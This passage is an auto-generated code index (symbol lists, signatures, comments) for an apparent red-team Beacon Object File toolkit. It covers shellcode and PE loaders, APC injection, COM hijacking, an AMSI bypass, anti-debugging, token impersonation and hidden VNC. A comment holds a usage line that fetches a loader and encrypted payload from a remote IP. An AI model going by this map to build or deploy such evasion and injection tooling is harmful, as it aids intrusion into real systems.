66, "name": "__imp_MultiByteToWideChar", "signature": "extern PVOID __imp_MultiByteToWideChar;"}, {"kind": "variable", "line": 67, "name": "__imp_WideCharToMultiByte", "signature": "extern PVOID __imp_WideCharToMultiByte;"}, {"kind": "variable", "line": 68, "name": "__imp_LocalAlloc", "signature": "extern PVOID __imp_LocalAlloc;"}, {"kind": "variable", "line": 69, "name": "__imp_LocalFree", "signature": "extern PVOID __imp_LocalFree;"}, {"kind": "variable", "line": 70, "name": "__imp_RtlZeroMemory", "signature": "extern PVOID __imp_RtlZeroMemory;"}, {"kind": "variable", "line": 71, "name": "__imp_RtlCopyMemory", "signature": "extern PVOID __imp_RtlCopyMemory;"}, {"kind": "variable", "line": 72, "name": "__imp_GetCurrentProcess", "signature": "extern PVOID __imp_GetCurrentProcess;"}, {"kind": "macro", "line": 1, "name": "WIN32_LEAN_AND_MEAN", "signature": "#define WIN32_LEAN_AND_MEAN"}, {"kind": "macro", "line": 38, "name": "NT_SUCCESS", "signature": "#define NT_SUCCESS(Status)"}, {"kind": "macro", "line": 39, "name": "NtCurrentProcess", "signature": "#define NtCurrentProcess()"}, {"kind": "macro", "line": 41, "name": "PROV_RSA_AES", "signature": "#define PROV_RSA_AES"}, {"kind": "macro", "line": 42, "name": "CRYPT_VERIFYCONTEXT", "signature": "#define CRYPT_VERIFYCONTEXT"}, {"kind": "macro", "line": 43, "name": "CALG_SHA_256", "signature": "#define CALG_SHA_256"}, {"kind": "macro", "line": 44, "name": "CALG_AES_256", "signature": "#define CALG_AES_256"}, {"kind": "macro", "line": 46, "name": "WINHTTP_ACCESS_TYPE_DEFAULT_PROXY", "signature": "#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY"}, {"kind": "macro", "line": 47, "name": "WINHTTP_NO_PROXY_NAME", "signature": "#define WINHTTP_NO_PROXY_NAME"}, {"kind": "macro", "line": 48, "name": "WINHTTP_NO_PROXY_BYPASS", "signature": "#define WINHTTP_NO_PROXY_BYPASS"}, {"kind": "macro", "line": 49, "name": "WINHTTP_NO_REFERER", "signature": "#define WINHTTP_NO_REFERER"}, {"kind": "macro", "line": 50, "name": "WINHTTP_DEFAULT_ACCEPT_TYPES", "signature": "#define WINHTTP_DEFAULT_ACCEPT_TYPES"}, {"kind": "macro", "line": 51, "name": "WINHTTP_NO_ADDITIONAL_HEADERS", "signature": "#define WINHTTP_NO_ADDITIONAL_HEADERS"}, {"kind": "macro", "line": 52, "name": "WINHTTP_NO_REQUEST_DATA", "signature": "#define WINHTTP_NO_REQUEST_DATA"}]}, {"id": "shellcodeloader.c", "kind": "module", "label": "shellcodeloader.c", "language": "c", "sha256": "dec0887a2c468da8", "symbol_count": 38, "symbols": [{"kind": "struct", "line": 51, "name": "_CLIENT_ID"}, {"kind": "struct", "line": 56, "name": "_UNICODE_STRING"}, {"kind": "struct", "line": 62, "name": "_OBJECT_ATTRIBUTES"}, {"doc": "================================ ESTRUCTURAS DE PEB (para _GetModuleHandle) ================================", "kind": "struct", "line": 83, "name": "_PEB_LDR_DATA"}, {"kind": "struct", "line": 89, "name": "_LDR_MODULE"}, {"kind": "struct", "line": 105, "name": "_PEB"}, {"doc": "================================ DESCARGA (reutilizada de tu loader) ================================", "kind": "struct", "line": 255, "name": "DATA"}, {"doc": "================================ TIPOS NECESARIOS ================================", "kind": "type_alias", "line": 46, "name": "NTSTATUS", "signature": "typedef LONG NTSTATUS;"}, {"doc": "ifndef NT_SUCCESS define NT_SUCCESS(Status) ((NTSTATUS)(Status) >= 0) endif", "kind": "type_alias", "line": 50, "name": "UniqueProcess", "signature": "typedef struct _CLIENT_ID { PVOID UniqueProcess;"}, {"kind": "type_alias", "line": 55, "name": "Length", "signature": "typedef struct _UNICODE_STRING { USHORT Length;"}, {"kind": "type_alias", "line": 61, "name": "Length", "signature": "typedef struct _OBJECT_ATTRIBUTES { ULONG Length;"}, {"doc": "================================ ESTRUCTURAS DE PEB (para _GetModuleHandle) ================================", "kind": "type_alias", "line": 83, "name": "Reserved1", "signature": "typedef struct _PEB_LDR_DATA { BYTE Reserved1[8];"}, {"kind": "type_alias", "line": 88, "name": "InLoadOrderModuleList", "signature": "typedef struct _LDR_MODULE { LIST_ENTRY InLoadOrderModuleList;"}, {"kind": "type_alias", "line": 104, "name": "Reserved1", "signature": "typedef struct _PEB { BYTE Reserved1[2];"}, {"kind": "type_alias", "line": 259, "name": "HINTERNET", "signature": "typedef void* HINTERNET;"}, {"doc": "================================ FUNCIONES AUXILIARES ================================", "kind": "function", "line": 123, "name": "my_memcpy", "signature": "static void* my_memcpy(void* dst, const void* src, size_t len)"}, {"kind": "function", "line": 130, "name": "my_strlen", "signature": "static int my_strlen(const char* str)"}, {"kind": "function", "line": 136, "name": "my_atoi", "signature": "static int my_atoi(const char* str)"}, {"kind": "function", "line": 145, "name": "ParseArgs", "signature": "static void ParseArgs(const char* args, int alen,\n                      DWORD* pid, char* dll, ch..."}, {"doc": "================================ HASHING FNV-1a ================================", "kind": "function", "line": 185, "name": "HashStringFowlerNollVoVariant1aA", "signature": "ULONG HashStringFowlerNollVoVariant1aA(LPCSTR String)"}, {"kind": "function", "line": 194, "name": "HashStringFowlerNollVoVariant1aW", "signature": "ULONG HashStringFowlerNollVoVariant1aW(LPCWSTR String)"}, {"doc": "================================ RESOLUCIÓN MANUAL DE MÓDULOS Y FUNCIONES ================================", "kind": "function", "line": 206, "name": "_GetModuleHandle", "signature": "HMODULE _GetModuleHandle(ULONG dllHash)"}, {"kind": "function", "line": 223, "name": "_GetProcAddress", "signature": "FARPROC _GetProcAddress(HMODULE dllBase, ULONG funcHash)"}, {"kind": "function", "line": 269, "name": "GetData", "signature": "DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,\n             LPVOID (WINAPI *pVirtua..."}, {"doc": "================================ BÚSQUEDA DE MEMORY HOLE ================================", "kind": "function", "line": 392, "name": "findMemoryHole", "signature": "UINT_PTR findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size)"}, {"doc": "================================ FUNCIÓN PRINCIPAL ================================", "kind": "function", "line": 419, "name": "go", "signature": "void go(char *args, int alen)"}, {"doc": "================================ IMPORTS DIRECTOS ================================", "kind": "variable", "line": 40, "name": "__imp_LoadLibraryA", "signature": "extern PVOID __imp_LoadLibraryA;"}, {"kind": "variable", "line": 41, "name": "__imp_GetProcAddress", "signature": "extern PVOID __imp_GetProcAddress;"}, {"kind": "macro", "line": 33, "name": "WIN32_LEAN_AND_MEAN", "signature": "#define WIN32_LEAN_AND_MEAN"}, {"kind": "macro", "line": 48, "name": "NT_SUCCESS", "signature": "#define NT_SUCCESS(Status)"}, {"kind": "macro", "line": 71, "name": "InitializeObjectAttributes", "signature": "#define InitializeObjectAttributes(p, n, a, r, s)"}, {"kind": "macro", "line": 261, "name": "WINHTTP_ACCESS_TYPE_DEFAULT_PROXY", "signature": "#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY"}, {"kind": "macro", "line": 262, "name": "WINHTTP_NO_PROXY_NAME", "signature": "#define WINHTTP_NO_PROXY_NAME"}, {"kind": "macro", "line": 263, "name": "WINHTTP_NO_PROXY_BYPASS", "signature": "#define WINHTTP_NO_PROXY_BYPASS"}, {"kind": "macro", "line": 264, "name": "WINHTTP_NO_REFERER", "signature": "#define WINHTTP_NO_REFERER"}, {"kind": "macro", "line": 265, "name": "WINHTTP_DEFAULT_ACCEPT_TYPES", "signature": "#define WINHTTP_DEFAULT_ACCEPT_TYPES"}, {"kind": "macro", "line": 266, "name": "WINHTTP_NO_ADDITIONAL_HEADERS", "signature": "#define WINHTTP_NO_ADDITIONAL_HEADERS"}, {"kind": "macro", "line": 267, "name": "WINHTTP_NO_REQUEST_DATA", "signature": "#define WINHTTP_NO_REQUEST_DATA"}]}, {"id": "sudo.c", "kind": "module", "label": "sudo.c", "language": "c", "sha256": "00b6df74e3757a91", "symbol_count": 21, "symbols": [{"kind": "struct", "line": 33, "name": "tagPROCESSENTRY32"}, {"kind": "struct", "line": 265, "name": "tagPROCESSENTRY32"}, {"doc": "define TH32CS_SNAPPROCESS 0x00000002", "kind": "type_alias", "line": 32, "name": "dwSize", "signature": "typedef struct tagPROCESSENTRY32 { DWORD dwSize;"}, {"doc": "define TH32CS_SNAPPROCESS 0x00000002", "kind": "type_alias", "line": 264, "name": "dwSize", "signature": "typedef struct tagPROCESSENTRY32 { DWORD dwSize;"}, {"kind": "function", "line": 46, "name": "my_stricmp", "signature": "static int my_stricmp(const char* s1, const char* s2)"}, {"kind": "function", "line": 59, "name": "go", "signature": "void go(char *args, int alen)"}, {"kind": "function", "line": 278, "name": "my_stricmp", "signature": "static int my_stricmp(const char* s1, const char* s2)"}, {"kind": "function", "line": 291, "name": "go", "signature": "void go(char *args, int alen)"}, {"doc": "Símbolos garantizados en g_symbol_table", "kind": "variable", "line": 25, "name": "__imp_LoadLibraryA", "signature": "extern PVOID __imp_LoadLibraryA;"}, {"kind": "variable", "line": 26, "name": "__imp_GetProcAddress", "signature": "extern PVOID __imp_GetProcAddress;"}, {"kind": "variable", "line": 27, "name": "__imp_CloseHandle", "signature": "extern PVOID __imp_CloseHandle;"}, {"kind": "variable", "line": 28, "name": "__imp_ImpersonateLoggedOnUser", "signature": "extern PVOID __imp_ImpersonateLoggedOnUser;"}, {"kind": "variable", "line": 29, "name": "__imp_RevertToSelf", "signature": "extern PVOID __imp_RevertToSelf;"}, {"doc": "Símbolos garantizados en g_symbol_table", "kind": "variable", "line": 257, "name": "__imp_LoadLibraryA", "signature": "extern PVOID __imp_LoadLibraryA;"}, {"kind": "variable", "line": 258, "name": "__imp_GetProcAddress", "signature": "extern PVOID __imp_GetProcAddress;"}, {"kind": "variable", "line": 259, "name": "__imp_CloseHandle", "signature": "extern PVOID __imp_CloseHandle;"}, {"kind": "variable", "line": 260, "name": "__imp_ImpersonateLoggedOnUser", "signature": "extern PVOID __imp_ImpersonateLoggedOnUser;"}, {"kind": "variable", "line": 261, "name": "__imp_RevertToSelf", "signature": "extern PVOID __imp_RevertToSelf;"}, {"kind": "macro", "line": 20, "name": "WIN32_LEAN_AND_MEAN", "signature": "#define WIN32_LEAN_AND_MEAN"}, {"kind": "macro", "line": 31, "name": "TH32CS_SNAPPROCESS", "signature": "#define TH32CS_SNAPPROCESS"}, {"kind": "macro", "line": 263, "name": "TH32CS_SNAPPROCESS", "signature": "#define TH32CS_SNAPPROCESS"}]}], "type": "CodePropertyGraph", "version": "1.0"}
```

---

## Architecture Reference

### C (7 files)

#### `desktop_vnc.c`
**Path:** `desktop_vnc.c`

**Functions:**
- `heap_get` (line 141) `static void *heap_get(SIZE_T size)`
- `heap_drop` (line 147) `static void heap_drop(void *ptr)`
- `memzero` (line 153) `static void memzero(void *dst, SIZE_T len)`
- `close_handle` (line 160) `static void close_handle(HANDLE handle)`
- `rows_differ` (line 166) `static int rows_differ(const unsigned short *a, const unsigned short *b, int words)`
- `load_module` (line 176) `static void *load_module(const char *name)`
- `proc_addr` (line 181) `static void *proc_addr(void *module, const char *name)`
- `fill_api` (line 188) `static void fill_api(api_t *api)`
- `b64_encode` (line 215) `static void b64_encode(const unsigned char *src, int len, char *dst, int *out_len)`
- `emit_b64` (line 246) `static void emit_b64(const unsigned char *data, int len, const char *header)`
- `rle_gray` (line 277) `static int rle_gray(unsigned char *dst, int dst_max, const unsigned char *gray, int count)`
- `append_str` (line 294) `static void append_str(char **cursor, const char *text)`
- `append_int` (line 300) `static void append_int(char **cursor, int value)`
- `parse_tokens` (line 318) `static void parse_tokens(const char *args, char tokens[8][32], int *token_count)`
- `token_int` (line 337) `static int token_int(const char *token, int fallback)`
- `go_snap` (line 354) `static void go_snap(const char *args)`
- `rgb565_capture` (line 502) `static void rgb565_capture(vnc_ctx_t *ctx)`
- `sock_send_all` (line 559) `static int sock_send_all(SOCKET sock, const char *data, int len)`
- `sock_recv_fill` (line 572) `static int sock_recv_fill(SOCKET sock, char *buffer, int len)`
- `put_u16` (line 585) `static void put_u16(char *dst, int value)`
- `put_u32` (line 591) `static void put_u32(char *dst, int value)`
- `rfb_handshake` (line 599) `static int rfb_handshake(SOCKET client, vnc_ctx_t *ctx)`
- `send_framebuffer_update` (line 647) `static void send_framebuffer_update(SOCKET client, vnc_ctx_t *ctx, int incremental)`
- `rfb_pointer_event` (line 710) `static void rfb_pointer_event(vnc_ctx_t *ctx, const char *msg, unsigned char *prev_mask)`
- `rfb_key_event` (line 740) `static void rfb_key_event(vnc_ctx_t *ctx, const char *msg)`
- `serve_client` (line 839) `static void serve_client(SOCKET client, vnc_ctx_t *ctx)`
- `vnc_server_thread` (line 932) `static DWORD WINAPI vnc_server_thread(void *arg)`
- `go_serve` (line 979) `static void go_serve(const char *args)`
- `go_stop` (line 1111) `static void go_stop(void)`
- `go` (line 1132) `void go(char *args, int alen)`
- `desktop` (line 13) `* watch the live desktop (MITRE T1021.005). * mode = view (default) or full (mouse + keyboard * injection, a documented lab capability). * stop signal the serve thread (named event) to exit. * * Every`
- `BeaconPrintf` (line 45) `extern void BeaconPrintf(int type, const char *fmt, ...);`
- `short` (line 77) `typedef unsigned short (WINAPI *htons_t)(unsigned short);`
- `long` (line 78) `typedef unsigned long (WINAPI *htonl_t)(unsigned long);`

**Macros:**
- `WIN32_LEAN_AND_MEAN` (line 29) `#define WIN32_LEAN_AND_MEAN`
- `CALLBACK_OUTPUT` (line 33) `#define CALLBACK_OUTPUT`
- `CALLBACK_ERROR` (line 34) `#define CALLBACK_ERROR`
- `DVNC_MAX_B64` (line 36) `#define DVNC_MAX_B64`
- `DVNC_CHUNK` (line 37) `#define DVNC_CHUNK`
- `DVNC_EVENT_NAME` (line 38) `#define DVNC_EVENT_NAME`
- `DVNC_DEFAULT_PORT` (line 39) `#define DVNC_DEFAULT_PORT`
- `DVNC_DEFAULT_SCALE` (line 40) `#define DVNC_DEFAULT_SCALE`
- `DVNC_POLL_MS` (line 41) `#define DVNC_POLL_MS`
- `FIONBIO_IOCTL` (line 42) `#define FIONBIO_IOCTL`

**Structs:**
- `api_t` (line 103)
- `vnc_ctx_t` (line 126)

**Variables:**
- `__imp_WSAStartup` (line 47) `extern void *__imp_WSAStartup;`
- `__imp_WSASocketA` (line 48) `extern void *__imp_WSASocketA;`
- `__imp_bind` (line 49) `extern void *__imp_bind;`
- `__imp_listen` (line 50) `extern void *__imp_listen;`
- `__imp_accept` (line 51) `extern void *__imp_accept;`
- `__imp_send` (line 52) `extern void *__imp_send;`
- `__imp_recv` (line 53) `extern void *__imp_recv;`
- `__imp_closesocket` (line 54) `extern void *__imp_closesocket;`
- `__imp_htons` (line 55) `extern void *__imp_htons;`
- `__imp_htonl` (line 56) `extern void *__imp_htonl;`
- `__imp_select` (line 57) `extern void *__imp_select;`
- `__imp_ioctlsocket` (line 58) `extern void *__imp_ioctlsocket;`
- `__imp_LoadLibraryA` (line 59) `extern void *__imp_LoadLibraryA;`
- `__imp_GetModuleHandleA` (line 60) `extern void *__imp_GetModuleHandleA;`
- `__imp_GetProcAddress` (line 61) `extern void *__imp_GetProcAddress;`
- `__imp_VirtualAlloc` (line 62) `extern void *__imp_VirtualAlloc;`
- `__imp_VirtualFree` (line 63) `extern void *__imp_VirtualFree;`
- `__imp_CreateThread` (line 64) `extern void *__imp_CreateThread;`
- `__imp_Sleep` (line 65) `extern void *__imp_Sleep;`
- `__imp_CloseHandle` (line 66) `extern void *__imp_CloseHandle;`
- `__imp_GetTickCount64` (line 67) `extern void *__imp_GetTickCount64;`

#### `getsystem.c`
**Path:** `getsystem.c`

**Functions:**
- `my_stricmp` (line 44) `static int my_stricmp(const char* s1, const char* s2)`
- `go` (line 57) `void go(char *args, int alen)`

**Macros:**
- `WIN32_LEAN_AND_MEAN` (line 20) `#define WIN32_LEAN_AND_MEAN`
- `TH32CS_SNAPPROCESS` (line 29) `#define TH32CS_SNAPPROCESS`

**Structs:**
- `tagPROCESSENTRY32` (line 31)

**Type_Aliases:**
- `dwSize` (line 30) `typedef struct tagPROCESSENTRY32 { DWORD dwSize;` - *define TH32CS_SNAPPROCESS 0x00000002*

**Variables:**
- `__imp_LoadLibraryA` (line 25) `extern PVOID __imp_LoadLibraryA;` - *Solo símbolos que SÍ están en g_symbol_table estándar*
- `__imp_GetProcAddress` (line 26) `extern PVOID __imp_GetProcAddress;`
- `__imp_CloseHandle` (line 27) `extern PVOID __imp_CloseHandle;`

#### `loader.c`
**Path:** `loader.c`

**Functions:**
- `my_stricmp` (line 92) `static int my_stricmp(const char *s1, const char *s2)` - *================================ FUNCIONES AUXILIARES ================================*
- `my_memcpy` (line 105) `static void* my_memcpy(void* dst, const void* src, size_t len)`
- `my_strcpy` (line 113) `static void my_strcpy(char* dst, const char* src)`
- `my_atoi` (line 118) `static int my_atoi(const char* str)`
- `ParseArgs` (line 127) `static void ParseArgs(const char* args, int alen,
                      char* host, int* port, ch...`
- `hookGetCommandLineW` (line 171) `LPWSTR hookGetCommandLineW()` - *================================ HOOKS ================================*
- `hookGetCommandLineA` (line 172) `LPSTR hookGetCommandLineA()`
- `hook__p___argv` (line 173) `char*** __cdecl hook__p___argv(void)`
- `hook__p___wargv` (line 174) `wchar_t*** __cdecl hook__p___wargv(void)`
- `hook__p___argc` (line 175) `int* __cdecl hook__p___argc(void)`
- `hook__wgetmainargs` (line 177) `int hook__wgetmainargs(int* _Argc, wchar_t*** _Argv, wchar_t*** _Env, int _useless_, void* _useless)`
- `hook__getmainargs` (line 183) `int hook__getmainargs(int* _Argc, char*** _Argv, char*** _Env, int _useless_, void* _useless)`
- `hookexit` (line 189) `int __cdecl hookexit(int status)`
- `hookExitProcess` (line 200) `void __stdcall hookExitProcess(UINT statuscode)`
- `masqueradeCmdline` (line 207) `void masqueradeCmdline()` - *================================ MASCARADA ================================*
- `GetNTHeaders` (line 304) `char* GetNTHeaders(char* pe_buffer)` - *================================ PE UTILS (SIN CAMBIOS NECESARIOS) ================================*
- `GetPEDirectory` (line 316) `IMAGE_DATA_DIRECTORY* GetPEDirectory(PVOID pe_buffer, size_t dir_id)`
- `RepairIAT` (line 326) `BOOL RepairIAT(PVOID modulePtr)`
- `my_stricmp` (line 383) `my_stricmp(func_name, "exit") == 0 ||
                    my_stricmp(func_name, "_Exit") == 0 ||
...`
- `RunPE` (line 404) `DWORD WINAPI RunPE(LPVOID lpParameter)`
- `PELoader` (line 410) `void PELoader(char* data, DWORD datasize)`
- `GetData` (line 508) `DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...` - *================================ DESCARGA ================================*
- `DecryptAES` (line 701) `void DecryptAES(char* shellcode, DWORD shellcodeLen, char* key, DWORD keyLen)` - *================================ AES DECRYPT ================================*
- `go` (line 770) `void go(char *args, int alen)` - *================================ FUNCIÓN PRINCIPAL BOF ================================*

**Macros:**
- `WIN32_LEAN_AND_MEAN` (line 20) `#define WIN32_LEAN_AND_MEAN`
- `NT_SUCCESS` (line 47) `#define NT_SUCCESS(Status)`
- `NtCurrentProcess` (line 50) `#define NtCurrentProcess()`
- `PROV_RSA_AES` (line 65) `#define PROV_RSA_AES`
- `CRYPT_VERIFYCONTEXT` (line 66) `#define CRYPT_VERIFYCONTEXT`
- `CALG_SHA_256` (line 67) `#define CALG_SHA_256`
- `CALG_AES_256` (line 68) `#define CALG_AES_256`
- `WINHTTP_ACCESS_TYPE_DEFAULT_PROXY` (line 70) `#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY`
- `WINHTTP_NO_PROXY_NAME` (line 71) `#define WINHTTP_NO_PROXY_NAME`
- `WINHTTP_NO_PROXY_BYPASS` (line 72) `#define WINHTTP_NO_PROXY_BYPASS`
- `WINHTTP_NO_REFERER` (line 73) `#define WINHTTP_NO_REFERER`
- `WINHTTP_DEFAULT_ACCEPT_TYPES` (line 74) `#define WINHTTP_DEFAULT_ACCEPT_TYPES`
- `WINHTTP_NO_ADDITIONAL_HEADERS` (line 75) `#define WINHTTP_NO_ADDITIONAL_HEADERS`
- `WINHTTP_NO_REQUEST_DATA` (line 76) `#define WINHTTP_NO_REQUEST_DATA`

**Structs:**
- `_BASE_RELOCATION_ENTRY` (line 40)
- `_MODULEINFO` (line 52)
- `DATA` (line 35) - *================================ TIPOS MANUALES ================================*

**Type_Aliases:**
- `12` (line 39) `typedef struct _BASE_RELOCATION_ENTRY { WORD Offset : 12;`
- `NTSTATUS` (line 44) `typedef LONG NTSTATUS;`
- `lpBaseOfDll` (line 51) `typedef struct _MODULEINFO { LPVOID lpBaseOfDll;` - *define NtCurrentProcess() ((HANDLE)(LONG_PTR)-1)*
- `HCRYPTPROV` (line 57) `typedef ULONG_PTR HCRYPTPROV;`
- `HCRYPTHASH` (line 59) `typedef ULONG_PTR HCRYPTHASH;`
- `HCRYPTKEY` (line 60) `typedef ULONG_PTR HCRYPTKEY;`
- `HINTERNET` (line 61) `typedef void* HINTERNET;`
- `ALG_ID` (line 62) `typedef WORD ALG_ID;`
- `INTERNET_PORT` (line 63) `typedef WORD INTERNET_PORT;`

**Variables:**
- `__imp_LoadLibraryA` (line 29) `extern PVOID __imp_LoadLibraryA;` - *You should have received a copy of the icense along with Black Basalt Beacon BOF LazyLoader.  If not, see <https://lazyown.ct.ws/>. Copyright (c) LazyOwn RedTeam 2025. All rights reserved.  define WIN32_LEAN_AND_MEAN include <windows.h> include "beacon.h" ================================= Ejemplo de uso: bof:http://10.10.14.91/loader.x64.o 10.10.14.91:80 cipher.bin key.bin ================================= ================================ IMPORTS DIRECTOS ================================*
- `__imp_GetProcAddress` (line 30) `extern PVOID __imp_GetProcAddress;`

#### `loader2.c`
**Path:** `loader2.c`

**Functions:**
- `IsMemoryReadableSafe` (line 93) `static BOOLEAN IsMemoryReadableSafe(LPVOID ptr, SIZE_T size)` - *=============== SAFE MEMORY VALIDATION ===============*
- `CorrectedAPCBasedInjection` (line 128) `static BOOLEAN CorrectedAPCBasedInjection(DWORD target_pid, LPVOID shellcode, SIZE_T shellcode_size)` - *=============== CORRECTED APC-BASED INJECTION (NOT TRULY THREADLESS) ===============*
- `FunctionalCOMHijack` (line 226) `static BOOLEAN FunctionalCOMHijack()` - *=============== FUNCTIONAL COM HIJACKING WITH TRIGGER ===============*
- `EnhancedVectoredExceptionHandler` (line 319) `static LONG WINAPI EnhancedVectoredExceptionHandler(PEXCEPTION_POINTERS ExceptionInfo)` - *=============== ENHANCED VEH HANDLER WITH ANTI-DEBUGGING ===============*
- `EnhancedAMSIBypass` (line 379) `static BOOLEAN EnhancedAMSIBypass()` - *=============== ENHANCED AMSI BYPASS ===============*
- `EnhancedMemoryFluctuationWithAdvancedVEH` (line 421) `static BOOLEAN EnhancedMemoryFluctuationWithAdvancedVEH()` - *=============== ENHANCED MEMORY FLUCTUATION ===============*
- `main` (line 477) `int main(int argc, char* argv[])` - *=============== MAIN APPLICATION - FULLY CORRECTED ===============*

**Macros:**
- `APC_TARGET_DLL` (line 25) `#define APC_TARGET_DLL`
- `REMOTE_THREADLESS_PORT` (line 26) `#define REMOTE_THREADLESS_PORT`
- `TRIGGER_FILE` (line 27) `#define TRIGGER_FILE`
- `MALICIOUS_CLSID` (line 30) `#define MALICIOUS_CLSID`
- `MALICIOUS_INTERFACE_IID` (line 31) `#define MALICIOUS_INTERFACE_IID`
- `REGISTRY_KEY_SOFTWARE_CLASSES` (line 32) `#define REGISTRY_KEY_SOFTWARE_CLASSES`
- `TRIGGER_CLASS` (line 33) `#define TRIGGER_CLASS`
- `VEH_EXCEPTION_CODE` (line 36) `#define VEH_EXCEPTION_CODE`
- `VEH_NONCONTINUABLE` (line 37) `#define VEH_NONCONTINUABLE`
- `VEH_SINGLE_STEP` (line 38) `#define VEH_SINGLE_STEP`

#### `loader_fluc.c`
**Path:** `loader_fluc.c`
**File Doc:** *================================ TIPOS DE WINDOWS FALTANTES (BOF) ================================*

**Functions:**
- `my_memcpy` (line 92) `static void* my_memcpy(void* d, const void* s, SIZE_T n)` - *================================ AUX CRT-FREE ================================*
- `my_stricmp` (line 93) `static int my_stricmp(const char* a, const char* b)`
- `VEH` (line 98) `static LONG CALLBACK VEH(PEXCEPTION_POINTERS p)` - *================================ VEH ================================*
- `InstallHook` (line 122) `static BOOL InstallHook(BYTE* target, LPVOID hook, BYTE* backup)` - *================================ TRAMPOLÍN + HOOK SLEEP ================================*
- `RemoveHook` (line 137) `static void RemoveHook(BYTE* target, BYTE* backup)`
- `HookedSleep` (line 144) `static void WINAPI HookedSleep(DWORD ms)`
- `GetNTHeaders` (line 173) `char* GetNTHeaders(char* pe_buffer)` - *================================ PE LOADER (YA LO TENÍAS) ================================*
- `GetPEDirectory` (line 184) `IMAGE_DATA_DIRECTORY* GetPEDirectory(PVOID pe_buffer, size_t dir_id)`
- `RepairIAT` (line 193) `BOOL RepairIAT(PVOID modulePtr)`
- `RunPE` (line 243) `DWORD WINAPI RunPE(LPVOID lpParameter)`
- `PELoader` (line 249) `void PELoader(char* data, DWORD datasize)`
- `DecryptAES` (line 361) `void DecryptAES(char* data, DWORD* dataLen, char* key, DWORD keyLen)` - *================================ AES DECRYPT (YA LO TENÍAS) ================================*
- `GetData` (line 405) `DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...` - *================================ DOWNLOAD (YA LO TENÍAS) ================================*
- `ParseArgs` (line 494) `static void ParseArgs(const char* args, int alen, char* host, int* port, char* pe, char* key, BOO...` - *================================ PARSER ARGS ================================*
- `go` (line 523) `void go(char *args, int alen)` - *================================ GO ================================*

**Macros:**
- `WIN32_LEAN_AND_MEAN` (line 1) `#define WIN32_LEAN_AND_MEAN`
- `NT_SUCCESS` (line 38) `#define NT_SUCCESS(Status)`
- `NtCurrentProcess` (line 39) `#define NtCurrentProcess()`
- `PROV_RSA_AES` (line 41) `#define PROV_RSA_AES`
- `CRYPT_VERIFYCONTEXT` (line 42) `#define CRYPT_VERIFYCONTEXT`
- `CALG_SHA_256` (line 43) `#define CALG_SHA_256`
- `CALG_AES_256` (line 44) `#define CALG_AES_256`
- `WINHTTP_ACCESS_TYPE_DEFAULT_PROXY` (line 46) `#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY`
- `WINHTTP_NO_PROXY_NAME` (line 47) `#define WINHTTP_NO_PROXY_NAME`
- `WINHTTP_NO_PROXY_BYPASS` (line 48) `#define WINHTTP_NO_PROXY_BYPASS`
- `WINHTTP_NO_REFERER` (line 49) `#define WINHTTP_NO_REFERER`
- `WINHTTP_DEFAULT_ACCEPT_TYPES` (line 50) `#define WINHTTP_DEFAULT_ACCEPT_TYPES`
- `WINHTTP_NO_ADDITIONAL_HEADERS` (line 51) `#define WINHTTP_NO_ADDITIONAL_HEADERS`
- `WINHTTP_NO_REQUEST_DATA` (line 52) `#define WINHTTP_NO_REQUEST_DATA`

**Structs:**
- `_MODULEINFO` (line 36)
- `DATA` (line 77) - *================================ TIPOS ================================*
- `SLEEP_HOOK` (line 78)
- `FLUX_CTX` (line 79)

**Type_Aliases:**
- `HINTERNET` (line 8) `typedef void* HINTERNET;` - *================================ TIPOS DE WINDOWS FALTANTES (BOF) ================================*
- `HCRYPTPROV` (line 9) `typedef void* HCRYPTPROV;`
- `HCRYPTHASH` (line 10) `typedef void* HCRYPTHASH;`
- `HCRYPTKEY` (line 11) `typedef void* HCRYPTKEY;`
- `NTSTATUS` (line 12) `typedef ULONG NTSTATUS;`
- `ALG_ID` (line 13) `typedef WORD ALG_ID;`
- `LPCWSTR` (line 14) `typedef const wchar_t* LPCWSTR;`
- `LPWSTR` (line 15) `typedef wchar_t* LPWSTR;`
- `LPCSTR` (line 16) `typedef const char* LPCSTR;`
- `LPSTR` (line 17) `typedef char* LPSTR;`
- `LONG` (line 18) `typedef long LONG;`
- `DWORD` (line 19) `typedef unsigned long DWORD;`
- `WORD` (line 20) `typedef unsigned short WORD;`
- `LPVOID` (line 21) `typedef void* LPVOID;`
- `HANDLE` (line 22) `typedef void* HANDLE;`
- `BOOL` (line 23) `typedef int BOOL;`
- `UINT` (line 24) `typedef unsigned int UINT;`
- `DWORD_PTR` (line 25) `typedef unsigned long long DWORD_PTR;`
- `LPDWORD` (line 26) `typedef DWORD* LPDWORD;`
- `LPBYTE` (line 27) `typedef BYTE* LPBYTE;`
- `LPCVOID` (line 28) `typedef const void* LPCVOID;`
- `HINTERNET` (line 29) `typedef void* HINTERNET;`
- `HCRYPTPROV` (line 30) `typedef void* HCRYPTPROV;`
- `HCRYPTHASH` (line 31) `typedef void* HCRYPTHASH;`
- `HCRYPTKEY` (line 32) `typedef void* HCRYPTKEY;`
- `NTSTATUS` (line 33) `typedef ULONG NTSTATUS;`
- `ALG_ID` (line 34) `typedef WORD ALG_ID;`
- `LPDWORD_PTR` (line 35) `typedef DWORD_PTR* LPDWORD_PTR;`
- `lpBaseOfDll` (line 36) `typedef struct _MODULEINFO { LPVOID lpBaseOfDll;`

**Variables:**
- `__imp_LoadLibraryA` (line 57) `extern PVOID __imp_LoadLibraryA;` - *================================ IMPORTS DIRECTOS (BOF) ================================*
- `__imp_GetProcAddress` (line 58) `extern PVOID __imp_GetProcAddress;`
- `__imp_VirtualAlloc` (line 59) `extern PVOID __imp_VirtualAlloc;`
- `__imp_VirtualFree` (line 60) `extern PVOID __imp_VirtualFree;`
- `__imp_VirtualProtect` (line 61) `extern PVOID __imp_VirtualProtect;`
- `__imp_Sleep` (line 62) `extern PVOID __imp_Sleep;`
- `__imp_CreateThread` (line 63) `extern PVOID __imp_CreateThread;`
- `__imp_WaitForSingleObject` (line 64) `extern PVOID __imp_WaitForSingleObject;`
- `__imp_CloseHandle` (line 65) `extern PVOID __imp_CloseHandle;`
